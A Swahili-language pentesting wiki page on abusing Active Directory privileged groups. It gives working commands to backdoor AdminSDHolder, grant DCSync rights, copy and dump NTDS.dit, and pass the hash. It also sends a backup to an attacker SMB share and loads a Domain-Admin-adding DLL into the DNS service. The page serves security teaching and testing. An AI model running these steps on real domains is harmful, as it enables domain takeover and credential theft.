# <span class="translation-source-anchor" id="privileged-groups"></span>Vikundi vyenye Haki za Juu

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="well-known-groups-with-administration-privileges"></span>Vikundi vinavyojulikana vyenye haki za usimamizi

- **Administrators**
- **Domain Admins**
- **Enterprise Admins**

## Account Operators

Kikundi hiki kina mamlaka ya kuunda akaunti na vikundi ambavyo si wasimamizi kwenye domain. Aidha, kinaruhusu kuingia kwenye Domain Controller (DC) kwa njia ya ndani.

Ili kutambua washiriki wa kikundi hiki, amri ifuatayo hutekelezwa:

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

Kuongeza watumiaji wapya kunaruhusiwa, kama ilivyo kuingia kwenye DC ndani ya mashine yenyewe.<sup>[[1]](#references)</sup>

Njia inayotegemea masharti kutoka usimamizi wa akaunti hadi ufikiaji wa msimamizi wa ndani ni **kikundi cha kawaida kilichokabidhiwa ruhusa ya kusoma nenosiri la LAPS la kompyuta**. Kagua haki zinazotumika za kubadilisha uanachama wa kikundi hicho hicho, ikiwa kinalindwa, na ikiwa akaunti mpya au inayodhibitiwa inaweza kujiunga nacho. Onyesha upya token ya akaunti kabla ya kupima ruhusa yake ya kusoma LAPS ya kompyuta lengwa. Kwa Windows LAPS iliyosimbwa, ruhusa ya kusoma saraka na mamlaka ya kufumbua nenosiri ni mahitaji mawili tofauti; uanachama wa kikundi au uanachama wa Account Operators pekee hauthibitishi lolote kati ya hayo. Tazama [wigo wa Account Operators wa Microsoft](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups) na [ukabidhi wa Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory).

## <span class="translation-source-anchor" id="adminsdholder-group"></span>Kikundi cha AdminSDHolder

Orodha ya Udhibiti wa Ufikiaji (ACL) ya kikundi cha **AdminSDHolder** ni muhimu sana kwa sababu huweka ruhusa kwa “vikundi vinavyolindwa” vyote ndani ya Active Directory, vikiwemo vikundi vyenye mapendeleo ya juu. Utaratibu huu huhakikisha usalama wa vikundi hivi kwa kuzuia mabadiliko yasiyoidhinishwa.

Mshambuliaji anaweza kutumia udhaifu huu kwa kubadilisha ACL ya kikundi cha **AdminSDHolder**, na kumpa mtumiaji wa kawaida ruhusa kamili. Hilo lingempa mtumiaji huyo udhibiti kamili wa vikundi vyote vinavyolindwa. Ikiwa ruhusa za mtumiaji huyu zingebadilishwa au kuondolewa, zingerejeshwa kiotomatiki ndani ya saa moja kutokana na muundo wa mfumo.<sup>[[14]](#references)</sup>

Nyaraka za hivi karibuni za Windows Server bado huzichukulia baadhi ya vikundi vya operator vilivyojengewa ndani kama vitu **vinavyolindwa** (`Account Operators`, `Backup Operators`, `Print Operators`, `Server Operators`, `Domain Admins`, `Enterprise Admins`, `Key Admins`, `Enterprise Key Admins`, n.k.). Mchakato wa **SDProp** huendeshwa kwenye **PDC Emulator** kila baada ya dakika 60 kwa chaguo-msingi, huweka `adminCount=1`, na huzima urithishaji kwenye vitu vinavyolindwa. Hili linafaa kwa kudumisha ufikiaji na pia kwa kutafuta watumiaji waliokuwa na mapendeleo lakini walioondolewa kwenye kikundi kinacholindwa huku wakiendelea kuwa na ACL isiyorithiwa.<sup>[[12]](#references)</sup>

Amri za kukagua wanachama na kubadilisha ruhusa ni pamoja na:

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

```powershell
# Hunt users/groups that still have adminCount=1
Get-ADObject -LDAPFilter '(adminCount=1)' -Properties adminCount,distinguishedName |
  Select-Object distinguishedName
```

Skripti ya kuharakisha mchakato wa kurejesha inapatikana: [Invoke-ADSDPropagation.ps1](https://github.com/edemilliere/ADSI/blob/master/Invoke-ADSDPropagation.ps1).

Kwa maelezo zaidi, tembelea [ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence).<sup>[[14]](#references)</sup>

## AD Recycle Bin

Uwezo wa kuona vitu vilivyofutwa unadhibitiwa na ruhusa halisi za directory; jina la kundi pekee halithibitishi kwamba utambulisho unaotumika sasa unaweza kuorodhesha au kurejesha kitu. AD Recycle Bin lazima iwe imewezeshwa kabla ya ufutaji ili kitu kiweze kurejeshwa kikamilifu, na urejeshaji pia unahitaji Reanimate-Tombstones kwenye mzizi wa naming context, haki za kubadilisha jina, na CREATE_CHILD kwenye container lengwa. [Mwongozo wa Microsoft kuhusu Recycle Bin](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) na [kanuni za uidhinishaji wa kurejesha vitu vilivyofutwa](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004) zinatofautisha masharti haya. Utambulisho ulioidhinishwa wenye ruhusa ya kusoma vitu vilivyofutwa unaweza kukagua rekodi ambazo huenda zikafichua taarifa nyeti:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

Hii ni muhimu kwa **kufuatilia njia za awali za kupata mapendeleo**. Vitu vilivyofutwa bado vinaweza kufichua `lastKnownParent`, `memberOf`, `sIDHistory`, `adminCount`, SPN za zamani, au DN ya kundi lenye mapendeleo lililofutwa ambalo baadaye linaweza kurejeshwa na mwendeshaji mwingine.

Sifa zinazobainishwa na programu zinaweza pia kuhifadhi taarifa za zamani za vitambulisho vya kuingia wakati kitu bado kiko katika hali ya kufutwa. Chukulia hili kama kidokezo tofauti cha kufanyia uchunguzi: utambulisho unaotumika sasa lazima uruhusiwe kuorodhesha kitu kilichofutwa **na** kusoma sifa hiyo, thamani yake lazima iwe kitambulisho cha kuingia kinachoweza kutumika, na principal ambayo bado inatumika lazima ikikubali. Uanachama wa kundi au jina la akaunti iliyofutwa pekee havithibitishi hatua yoyote kati ya hizo; epuka kuonyesha thamani za vitambulisho vya kuingia wakati wa uorodheshaji wa kawaida. [Nyaraka za Microsoft kuhusu Recycle Bin](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) zinaeleza jinsi sifa zinavyohifadhiwa baada ya kufutwa.

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects `
  -Properties samAccountName,lastKnownParent,memberOf,sIDHistory,adminCount,servicePrincipalName |
  Select-Object samAccountName,lastKnownParent,adminCount,sIDHistory,servicePrincipalName
```

### <span class="translation-source-anchor" id="reanimating-a-deleted-account-through-delegated-acls"></span>Kufufua akaunti iliyofutwa kupitia ACL zilizokabidhiwa

Matokeo ya `WRITE` kutoka kwa zana ya ACL kwa akaunti iliyofutwa ni kidokezo, si uthibitisho kwamba ruhusa zote za kurejesha akaunti iliyofutwa zinafanya kazi.<sup>[[18]](#references)</sup> Kagua ACL ya kitu kilichofutwa na `lastKnownParent` moja kwa moja; njia za BloodHound huenda zisionyeshe ACL za vitu vilivyofutwa.<sup>[[19]](#references)</sup> Akaunti iliyorejeshwa inaweza kuhifadhi hash ya nenosiri lake, lakini kuirejesha hakufichui nenosiri wala kutoa haki za kuweka upya nenosiri. Uthibitishaji wa utambulisho bado unahitaji kitambulisho halali cha kuingia.<sup>[[19]](#references)</sup>

Ili kuorodhesha akaunti zilizofutwa zilizofichwa na kuthibitisha haki ya kuzifufua kutoka Linux, tumia `bloodyAD` pamoja na vidhibiti vya LDAP vya recycled-object na deactivated-link. Kisha rejesha akaunti uliyochagua kwa kutumia `sAMAccountName` yake. Badilisha domain, host, na utambulisho wa mfano ili zilingane na mazingira yanayotathminiwa; thibitisha DN lengwa na `lastKnownParent` kabla ya kufanya mabadiliko.<sup>[[19]](#references)</sup>

```bash
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get writable
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get object 'DC=example,DC=local' --attr nTSecurityDescriptor --resolve-sd | grep -i Reanimate-Tombstones
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065 --base 'CN=Deleted Objects,DC=example,DC=local' --filter '(sAMAccountName=*)' --attr sAMAccountName,lastKnownParent,objectSid
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' set restore target.user
```

### <span class="translation-source-anchor" id="domain-controller-access"></span>Ufikiaji wa Domain Controller

Ufikiaji wa faili kwenye DC umezuiwa isipokuwa mtumiaji ni mwanachama wa kikundi cha `Server Operators`, jambo linalobadilisha kiwango cha ufikiaji.

### <span class="translation-source-anchor" id="privilege-escalation"></span>Kupandisha Haki

Kwa kutumia `PsService` au `sc` kutoka Sysinternals, mtu anaweza kukagua na kubadilisha ruhusa za huduma. Kwa mfano, kikundi cha `Server Operators` kina udhibiti kamili wa huduma fulani, hivyo kuruhusu utekelezaji wa amri zozote na kupandisha haki:<sup>[[1]](#references)</sup>

```cmd
C:\> .\PsService.exe security AppReadiness
```

Amri hii inaonyesha kuwa `Server Operators` wana ufikiaji kamili, unaowezesha kubadilisha huduma ili kupata mamlaka ya juu zaidi.

## Backup Operators

Uanachama katika `Backup Operators` unaweza kutoa `SeBackupPrivilege` na `SeRestorePrivilege` kwenye host, kutegemea sera yake ya ndani na kipindi cha kuingia. Kagua **token inayotumika kwa mchakato unaoendesha amri** kwa `whoami /groups` na `whoami /priv`: uanachama pekee hauthibitishi kuwa `SeBackupPrivilege` ipo na imewezeshwa. Ikiwa privilege hiyo ipo lakini imezimwa, inaweza kuwezeshwa katika token hiyo; ikiwa haipo au imeondolewa, shughuli hizi za backup haziwezi kuitumia. `SeBackupPrivilege` inaruhusu **usomaji** wa data iliyolindwa kupitia API zinazotambua backup (kwa mfano, `FILE_FLAG_BACKUP_SEMANTICS` au `robocopy /B`); `SeRestorePrivilege` ni privilege tofauti kwa shughuli za kurejesha/kuandika. Kuorodhesha saraka na kunakili faili kwa njia ya kawaida si lazima kutumia utaratibu wa backup.<sup>[[1]](#references)</sup>

Ili kuorodhesha wanachama wa kikundi, endesha:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### <span class="translation-source-anchor" id="local-attack"></span>Shambulio la Ndani

Kwenye host ambayo token inayotumika ina `SeBackupPrivilege`, amri ifuatayo ya kunakili inayozingatia haki za nakala rudufu inaweza kusoma faili iliyolindwa:

1. Ingiza maktaba zinazohitajika:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. Ikiwa privilege ipo lakini imezimwa, iwezeshe na uthibitishe hali yake katika mchakato huu:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. Nakili faili kutoka saraka yenye ufikiaji uliozuiliwa, kwa mfano:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### <span class="translation-source-anchor" id="ad-attack"></span>Shambulio la AD

`NTDS.dit` ni hifadhidata ya Active Directory kwenye **kidhibiti cha kikoa (DC)**. Njia hii inahitaji tokeni inayofaa kwenye DC na uwezo wa kufikia volume iliyo na hifadhidata; uanachama wa Backup Operators mahali pengine hautoi uwezo wa kufikia DC fulani. Hifadhidata inayotumika kwa kawaida huwa imefungwa, kwa hivyo tumia shadow copy inayoweza kufikiwa au njia nyingine ya kuhifadhi nakala kabla ya kuinakili. Kuunda au kuweka shadow copy iweze kufikiwa pia kunategemea usanidi wa VSS wa host na haki za mtumiaji anayetekeleza amri. Mfano ulio hapa chini unadhania kuwa DC inahifadhi `NTDS.dit` kwenye `C:` chini ya `\Windows\NTDS`; rekebisha volume na njia ikiwa sivyo.

#### <span class="translation-source-anchor" id="using-diskshadowexe"></span>Kutumia diskshadow.exe

1. Ikiwa inaruhusiwa, unda shadow copy ya drive ya `C:` ya DC na uiweke iweze kufikiwa kama `F:`:

```cmd
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

2. Nakili `NTDS.dit` kutoka kwenye nakala ya kivuli:

```cmd
mkdir C:\Tools
Copy-FileSeBackupPrivilege F:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

Vinginevyo, tumia `robocopy` kunakili faili:

```cmd
robocopy /B F:\Windows\NTDS C:\Tools ntds.dit
```

3. Hifadhi hive ya `SYSTEM` ya DC kwa ajili ya uchimbaji wa data nje ya mfumo. `SAM` ni hifadhidata ya akaunti za ndani kwenye mifumo wanachama; hive ya `SAM` ya DC si mbadala wa `NTDS.dit` wala chanzo cha hash ya Administrator wa domain:

```cmd
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```

4. Hamisha `ntds.dit` na `SYSTEM.SAV` hadi kwenye mashine ya uchanganuzi na utoe hash za akaunti za kikoa. Badala yake, hive ya `SAM` iliyohifadhiwa kutoka kwenye mfumo mwanachama, pamoja na hive yake inayolingana ya `SYSTEM`, hutoa hash za akaunti za ndani:

```shell-session
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

5. Ikiwa hash ya Administrator wa **domain** ilipatikana kutoka `NTDS.dit`, inaweza kujaribiwa kwa uthibitishaji wa domain. Hash ya Administrator wa ndani kutoka `SAM.SAV` ni kitambulisho tofauti na haiwezi kutumika kujithibitisha kama Administrator wa domain.<sup>[[11]](#references)</sup>

```bash
# Use the recovered domain Administrator NT hash to authenticate without the cleartext password
netexec winrm <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> -x "whoami"

# Or execute via SMB using an exec method
netexec smb <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> --exec-method smbexec -x cmd
```

#### <span class="translation-source-anchor" id="using-wbadminexe"></span>Kutumia wbadmin.exe

1. Sanidi mfumo wa faili wa NTFS kwa seva ya SMB kwenye mashine ya mshambuliaji na hifadhi kwa muda vitambulisho vya SMB kwenye mashine lengwa.
2. Tumia `wbadmin.exe` kuhifadhi nakala rudufu ya mfumo na kutoa `NTDS.dit`:
   ```cmd
   net use X: \\<AttackIP>\sharename /user:smbuser password
   echo "Y" | wbadmin start backup -backuptarget:\\<AttackIP>\sharename -include:c:\windows\ntds
   wbadmin get versions
   echo "Y" | wbadmin start recovery -version:<date-time> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
   ```

Kwa onyesho la vitendo, tazama [VIDEO YA MAONYESHO NA IPPSEC](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610s).

## DnsAdmins

Wanachama wa kikundi cha **DnsAdmins** wanaweza kutumia vibaya haki zao kupakia DLL yoyote kwa haki za SYSTEM kwenye seva ya DNS, ambayo mara nyingi huwa kwenye Domain Controllers. Uwezo huu unatoa fursa kubwa ya kuitumia vibaya mifumo.

Ili kuorodhesha wanachama wa kikundi cha DnsAdmins, tumia:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

### <span class="translation-source-anchor" id="execute-arbitrary-dll-cve202140469"></span>Tekeleza DLL yoyote (CVE‑2021‑40469)

> [!NOTE]
> Udhaifu huu unaruhusu utekelezaji wa msimbo wowote kwa ruhusa za SYSTEM katika huduma ya DNS (kwa kawaida ndani ya DCs). Tatizo hili lilirekebishwa mwaka 2021.

Wanachama wanaweza kuifanya seva ya DNS ipakie DLL yoyote (kutoka kwenye mfumo wa ndani au kutoka sehemu ya kushiriki ya mbali) kwa kutumia amri kama vile:

```bash
dnscmd [dc.computername] /config /serverlevelplugindll c:\path\to\DNSAdmin-DLL.dll
dnscmd [dc.computername] /config /serverlevelplugindll \\1.2.3.4\share\DNSAdmin-DLL.dll
An attacker could modify the DLL to add a user to the Domain Admins group or execute other commands with SYSTEM privileges. Example DLL modification and msfvenom usage:

# If dnscmd is not installed run from aprivileged PowerShell session:
Install-WindowsFeature -Name RSAT-DNS-Server -IncludeManagementTools
```

```c
// Modify DLL to add user
DWORD WINAPI DnsPluginInitialize(PVOID pDnsAllocateFunction, PVOID pDnsFreeFunction)
{
    system("C:\\Windows\\System32\\net.exe user Hacker T0T4llyrAndOm... /add /domain");
    system("C:\\Windows\\System32\\net.exe group \"Domain Admins\" Hacker /add /domain");
}
```

```bash
// Generate DLL with msfvenom
msfvenom -p windows/x64/exec cmd='net group "domain admins" <username> /add /domain' -f dll -o adduser.dll
```

Kuanzisha upya huduma ya DNS (jambo ambalo huenda likahitaji ruhusa za ziada) ni muhimu ili DLL ipakiwe:

```csharp
sc.exe \\dc01 stop dns
sc.exe \\dc01 start dns
```

Kwa maelezo zaidi kuhusu mbinu hii ya mashambulizi, rejelea ired.team.

#### Mimilib.dll

Pia inawezekana kutumia mimilib.dll kutekeleza amri kwa kuibadilisha ili itekeleze amri maalumu au reverse shells. [Soma chapisho hili](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html) kwa maelezo zaidi.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="wpad-record-for-mitm"></span>Rekodi ya WPAD kwa MitM

DnsAdmins wanaweza kubadilisha rekodi za DNS ili kufanya mashambulizi ya Man-in-the-Middle (MitM) kwa kuunda rekodi ya WPAD baada ya kuzima orodha ya kimataifa ya kuzuia hoja. Zana kama Responder au Inveigh zinaweza kutumiwa kughushi utambulisho na kunasa trafiki ya mtandao.

### Event Log Readers
Wanachama wanaweza kufikia kumbukumbu za matukio na huenda wakapata taarifa nyeti kama nywila zilizo katika maandishi ya kawaida au maelezo ya utekelezaji wa amri:

```bash
# Get members and search logs for sensitive information
Get-NetGroupMember -Identity "Event Log Readers" -Recurse
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
```

## <span class="translation-source-anchor" id="exchange-windows-permissions"></span>Ruhusa za Exchange Windows

Kikundi hiki kinaweza kurekebisha DACLs kwenye kitu cha domain, jambo linaloweza kutoa haki za DCSync. Mbinu za kupandisha kiwango cha haki kwa kutumia kikundi hiki zimeelezwa kwa kina katika hazina ya GitHub ya Exchange-AD-Privesc.

```bash
# List members
Get-NetGroupMember -Identity "Exchange Windows Permissions" -Recurse
```

Ikiwa unaweza kutenda kama mshiriki wa kikundi hiki, njia ya kawaida ya kutumia vibaya uwezo huo ni kumpa principal anayedhibitiwa na mshambuliaji haki za urudufishaji zinazohitajika kwa [DCSync](dcsync.md):

```bash
Add-DomainObjectAcl -TargetIdentity "DC=testlab,DC=local" -PrincipalIdentity attacker -Rights DCSync
Get-ObjectAcl -DistinguishedName "DC=testlab,DC=local" -ResolveGUIDs | ?{$_.IdentityReference -match 'attacker'}
```

Kihistoria, **PrivExchange** iliunganisha ufikiaji wa kisanduku cha barua, kulazimisha uthibitishaji wa Exchange, na LDAP relay ili kupata uwezo huohuo. Hata pale ambapo njia hiyo ya relay imezuiwa, uanachama wa moja kwa moja katika `Exchange Windows Permissions` au udhibiti wa seva ya Exchange bado ni njia yenye thamani kubwa ya kupata haki za kurudia data ya domain.

## <span class="translation-source-anchor" id="hyper-v-administrators"></span>Wasimamizi wa Hyper-V

Wasimamizi wa Hyper-V wana ufikiaji kamili wa Hyper-V, unaoweza kutumiwa kupata udhibiti wa Domain Controllers zilizosanifishwa. Hii inajumuisha kunakili DC zinazoendelea kufanya kazi na kutoa NTLM hashes kutoka kwenye faili la NTDS.dit.

### <span class="translation-source-anchor" id="exploitation-example"></span>Mfano wa Matumizi Mabaya

Matumizi mabaya ya kawaida kwa vitendo ni **ufikiaji wa disks/checkpoints za DC nje ya mfumo unaoendeshwa** badala ya mbinu za zamani za LPE katika kiwango cha host. Kwa ufikiaji wa host ya Hyper-V, mtendaji anaweza kuunda checkpoint au kuhamisha nakala ya Domain Controller iliyosanifishwa, kuunganisha VHDX, na kutoa `NTDS.dit`, `SYSTEM`, na siri nyingine bila kugusa LSASS ndani ya guest:

```bash
# Host-side enumeration
Get-VM
Get-VHD -VMId <vm-guid>

# After exporting or checkpointing the DC, mount the disk read-only
Mount-VHD -Path 'C:\HyperV\Virtual Hard Disks\DC01.vhdx' -ReadOnly
```

Kutoka hapo, tumia tena utaratibu wa `Backup Operators` kunakili `Windows\NTDS\ntds.dit` na hives za registry nje ya mfumo unaoendesha. Utaratibu unaohusiana wa faili za nakala rudufu:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

## Group Policy Creators Owners	

Kikundi hiki kinawaruhusu wanachama kuunda Sera za Kikundi katika domain. Hata hivyo, wanachama wake hawawezi kutumia sera za kikundi kwa watumiaji au vikundi, wala kuhariri GPO zilizopo.

Jambo muhimu ni kwamba **mtu anayeunda GPO mpya anakuwa mmiliki wake** na kwa kawaida hupata ruhusa za kutosha kuihariri baadaye. Hiyo inamaanisha kikundi hiki kinaweza kutumiwa unapoweza kufanya mojawapo ya yafuatayo:

- kuunda GPO hasidi na kumshawishi msimamizi aiunganishe na OU/domain lengwa
- kuhariri GPO uliyounda ambayo tayari imeunganishwa mahali panapofaa
- kutumia vibaya ruhusa nyingine iliyokabidhiwa inayokuwezesha kuunganisha GPO, huku kikundi hiki kikikupa uwezo wa kuihariri

Kwa kawaida, matumizi mabaya kwa vitendo yanahusisha kuongeza mabadiliko ya **Immediate Task**, **startup script**, **local admin membership**, au **user rights assignment** kupitia faili za sera zinazohifadhiwa katika SYSVOL.<sup>[[3]](#references)[[4]](#references)[[13]](#references)[[16]](#references)</sup>

```bash
# Example with SharpGPOAbuse: add an immediate task that executes as SYSTEM
SharpGPOAbuse.exe --AddImmediateTask --TaskName "HT-Task" --Author TESTLAB\\Administrator --Command "cmd.exe" --Arguments "/c whoami > C:\\Windows\\Temp\\gpo.txt" --GPOName "Security Update"
```

Ikiwa unahariri GPO mwenyewe kupitia `SYSVOL`, kumbuka kuwa mabadiliko hayo pekee hayatoshi: `versionNumber`, `GPT.ini`, na wakati mwingine `gPCMachineExtensionNames` lazima pia zisasishwe, la sivyo wateja watapuuza usasishaji wa sera.<sup>[[9]](#references)</sup>

## Organization Management

Katika mazingira ambako **Microsoft Exchange** imesakinishwa, kundi maalumu linalojulikana kama **Organization Management** lina uwezo mkubwa. Kundi hili lina ruhusa ya **kufikia visanduku vya barua vya watumiaji wote wa domain** na lina **udhibiti kamili wa Organizational Unit (OU) ya 'Microsoft Exchange Security Groups'**. Udhibiti huu unajumuisha kundi la **`Exchange Windows Permissions`**, ambalo linaweza kutumiwa kupandisha mamlaka.

### <span class="translation-source-anchor" id="privilege-exploitation-and-commands"></span>Kutumia Vibaya Mamlaka na Amri

#### Print Operators

Wanachama wa kundi la **Print Operators** wana mamlaka kadhaa, ikiwemo **`SeLoadDriverPrivilege`**, inayowaruhusu **kuingia moja kwa moja kwenye Domain Controller**, kuizima, na kusimamia printa. Ili kutumia vibaya mamlaka haya, hasa ikiwa **`SeLoadDriverPrivilege`** haionekani katika muktadha ambao haujapandishwa mamlaka, ni lazima kukwepa User Account Control (UAC).<sup>[[1]](#references)</sup>

Ili kuorodhesha wanachama wa kundi hili, amri ifuatayo ya PowerShell hutumika:

```bash
Get-NetGroupMember -Identity "Print Operators" -Recurse
```

Kwenye Domain Controllers, kundi hili ni hatari kwa sababu Domain Controller Policy ya chaguo-msingi inawapa `Print Operators` **`SeLoadDriverPrivilege`**. Ukipata token yenye haki zilizoinuliwa ya mwanachama wa kundi hili, unaweza kuwezesha privilege hiyo na kupakia driver iliyosainiwa lakini yenye udhaifu ili kupata ufikiaji wa kernel/SYSTEM.<sup>[[2]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)[[17]](#references)</sup> Kwa maelezo kuhusu ushughulikiaji wa token, angalia [Token za Ufikiaji](../windows-local-privilege-escalation/access-tokens.md).

#### <span class="translation-source-anchor" id="remote-desktop-users"></span>Watumiaji wa Remote Desktop

Wanachama wa kundi hili wanapewa ufikiaji wa PC kupitia Remote Desktop Protocol (RDP). Ili kuorodhesha wanachama hawa, amri za PowerShell zinapatikana:

```bash
Get-NetGroupMember -Identity "Remote Desktop Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Desktop Users"
```

Maarifa zaidi kuhusu kutumia udhaifu wa RDP yanaweza kupatikana katika nyenzo maalumu za pentesting.

#### <span class="translation-source-anchor" id="remote-management-users"></span>Watumiaji wa Usimamizi wa Mbali

Wanachama wanaweza kufikia PC kupitia **Windows Remote Management (WinRM)**. Kuorodhesha wanachama hawa hufanywa kupitia:

```bash
Get-NetGroupMember -Identity "Remote Management Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Management Users"
```

Kwa mbinu za unyonyaji zinazohusiana na **WinRM**, nyaraka mahususi zinapaswa kurejelewa.

#### Server Operators

Kikundi hiki kina ruhusa za kufanya usanidi mbalimbali kwenye Domain Controllers, ikiwemo ruhusa za kuhifadhi na kurejesha nakala rudufu, kubadilisha saa ya mfumo, na kuzima mfumo.<sup>[[1]](#references)</sup> Ili kuorodhesha wanachama, amri iliyotolewa ni:

```bash
Get-NetGroupMember -Identity "Server Operators" -Recurse
```

Kwenye Domain Controllers, `Server Operators` kwa kawaida hurithi ruhusa za kutosha **kubadilisha usanidi au kuwasha/kusimamisha huduma** na pia hupokea `SeBackupPrivilege`/`SeRestorePrivilege` kupitia sera chaguomsingi ya DC. Kwa vitendo, hii huwafanya kuwa kiungo kati ya **matumizi mabaya ya udhibiti wa huduma** na **uchimbaji wa NTDS**:

```cmd
sc.exe \\dc01 query
sc.exe \\dc01 qc <service>
.\PsService.exe security <service>
```

Kushindwa kuorodhesha huduma hakumaanishi kwamba hakuna ufikiaji wa **huduma inayojulikana**. Service Control Manager hukagua `SC_MANAGER_ENUMERATE_SERVICE` kwa ajili ya kuorodhesha, tofauti na `SC_MANAGER_CONNECT`; kufungua huduma kwa jina hukagua ruhusa zake yenyewe, zikiwemo `SERVICE_CHANGE_CONFIG` na `SERVICE_START`. Kagua token inayotumika na ACL ya huduma hiyo hata kama `sc.exe query` ya jumla itashindwa. Ruhusa za kubadilisha usanidi pekee zinaonyesha uwezekano tu: utambulisho ambao huduma inaendeshwa nao, ruhusa za kuianzisha na kuisimamisha, na kichocheo kinachoweza kutumika bado ndivyo huamua kama inawezekana kupata kiwango cha juu zaidi cha upendeleo. Tazama [marejeleo ya Microsoft kuhusu haki za ufikiaji wa huduma](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Ikiwa ACL ya huduma inaipa kundi hili ruhusa za kubadilisha usanidi na kuanzisha huduma, elekeza huduma hiyo itekeleze amri yoyote, ianzishe kama `LocalSystem`, kisha rudisha `binPath` ya awali. Ikiwa udhibiti wa huduma umezuiwa, tumia mbinu za `Backup Operators` zilizo hapo juu kunakili `NTDS.dit`.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [ired.team – Akaunti Zenye Upendeleo na Upendeleo wa Token](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [2] [Tarlogic – Kutumia Vibaya SeLoadDriverPrivilege Kuongeza Upendeleo](https://www.tarlogic.com/en/blog/abusing-seloaddriverprivilege-for-privilege-escalation/)
- [3] [harmj0y – Kutumia Vibaya Ruhusa za GPO](https://blog.harmj0y.net/redteaming/abusing-gpo-permissions/)
- [4] [rastamouse – Kutumia Vibaya GPO, Sehemu ya 1 (Internet Archive)](https://web.archive.org/web/20190416075109/https://rastamouse.me/2019/01/gpo-abuse-part-1/)
- [5] [killswitch-GUI – HotLoad-Driver (ntloaddriver.cpp)](https://github.com/killswitch-GUI/HotLoad-Driver/blob/master/NtLoadDriver/EXE/NtLoadDriver-C%2B%2B/ntloaddriver.cpp#L13)
- [6] [tandasat – ExploitCapcom](https://github.com/tandasat/ExploitCapcom)
- [7] [TarlogicSecurity – EoPLoadDriver (eoploaddriver.cpp)](https://github.com/TarlogicSecurity/EoPLoadDriver/blob/master/eoploaddriver.cpp)
- [8] [FuzzySecurity – Capcom-Rootkit (Capcom.sys)](https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys)
- [9] [SpecterOps – Mwongozo wa Red Teamer kuhusu GPO na OU](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e)
- [10] [Microsoft Learn – Kitendakazi cha ZwLoadDriver](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver)
- [11] [HTB: Baby — LDAP Bila Utambulisho → Jaribio la Nywila kwa Akaunti Nyingi → SeBackupPrivilege → Msimamizi wa Domain](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)
- [12] [Microsoft Learn – Kiambatisho C: Akaunti na Makundi Yanayolindwa katika Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)
- [13] [WithSecure Labs – SharpGPOAbuse](https://labs.withsecure.com/tools/sharpgpoabuse)
- [14] [ired.team – Jinsi ya Kutumia Vibaya na Kuweka Mlango wa Nyuma kwenye AdminSDHolder ili Kudumisha Ufikiaji wa Domain Admin](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
